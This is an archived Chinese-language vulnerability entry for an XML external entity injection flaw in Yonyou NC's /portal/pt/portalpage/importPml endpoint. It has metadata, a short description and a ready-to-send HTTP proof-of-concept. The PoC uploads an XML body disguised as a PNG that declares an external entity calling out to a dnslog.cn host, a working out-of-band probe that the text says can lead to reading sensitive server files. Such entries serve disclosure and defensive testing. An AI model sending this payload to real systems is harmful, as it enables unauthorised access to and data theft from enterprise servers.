---
title: 用友 NC /portal/pt/portalpage/importPml XML 外部实体注入漏洞
cve: ''
severity: 高危
type: XML外部实体注入
vendor: 用友
product: 用友NC
published: '2026-03-13'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/WHpNL3-Og7LZbok66TzaMpTfTeGuDdUJgJLKa0K7T1lQeuxigwsORgiH_9TST3XmxXL6VptE0EX4tvPbtGQxgGbsHwig8O7aoH00sArypI3Ml6JFOf49mq4
references:
- https://mrxn.net/jswz/yonyou-nc-portaltemplate-importTemplate-xxe.html
- https://mrxn.net/jswz/yonyou-nc-portalpage-importPml-billitem-sqli.html
- https://cn-sec.com/archives/5072880.html
- https://www.ufida168.com/case_detail/3064.html
- https://cn-sec.com/archives/2639910.html
- https://www.ddpoc.com/DVB-2024-6685.html
- https://github.com/j2ekim/YonyouNC_Tip
- https://www.cnblogs.com/0day-li/p/19007070
- https://avd.aliyun.com/detail?id=AVD-2025-1773589
- https://cn-sec.com/archives/2517579.html
---

# 用友 NC /portal/pt/portalpage/importPml XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WHpNL3-Og7LZbok66TzaMpTfTeGuDdUJgJLKa0K7T1lQeuxigwsORgiH_9TST3XmxXL6VptE0EX4tvPbtGQxgGbsHwig8O7aoH00sArypI3Ml6JFOf49mq4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML外部实体注入
- **影响产品**：用友NC
- **收录日期**：2026-03-13
- **PoC 状态**：Public

## 描述

用友NC系统是用友面向大型集团企业推出的高端管理软件平台，基于J2EE架构和自研UAP平台构建，提供全球化集团管控、全产业链协同及动态企业建模能力。&nbsp;/portal/pt/portalpage/importPml接口存在 XML 外部实体注入（XXE）漏洞，攻击者可以通过该漏洞读取服务器上的敏感文件或执行其他恶意操作，从而对系统的安全性造成威胁。

## PoC

```http
POST /portal/pt/portalpage/importPml?pageId=login HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarybXJ4bi5uZXQ
Content-Length: 292
User-Agent: python-requests/2.23.0
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive

------WebKitFormBoundarybXJ4bi5uZXQ
Content-Disposition: form-data; name="file"; filename="1.png"

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "http://tz1wqu.dnslog.cn">
]>
<root>
  <TextResult>&xxe;</TextResult>
</root>
------WebKitFormBoundarybXJ4bi5uZXQ--
```

独立文件：[`pocs/2026/2026_用友-nc-portal-pt-portalpage-importpml-xml-外部实体注入漏洞.http`](../../pocs/2026/2026_用友-nc-portal-pt-portalpage-importpml-xml-外部实体注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/yonyou-nc-portaltemplate-importTemplate-xxe.html
- https://mrxn.net/jswz/yonyou-nc-portalpage-importPml-billitem-sqli.html
- https://cn-sec.com/archives/5072880.html
- https://www.ufida168.com/case_detail/3064.html
- https://cn-sec.com/archives/2639910.html
- https://www.ddpoc.com/DVB-2024-6685.html
- https://github.com/j2ekim/YonyouNC_Tip
- https://www.cnblogs.com/0day-li/p/19007070
- https://avd.aliyun.com/detail?id=AVD-2025-1773589
- https://cn-sec.com/archives/2517579.html
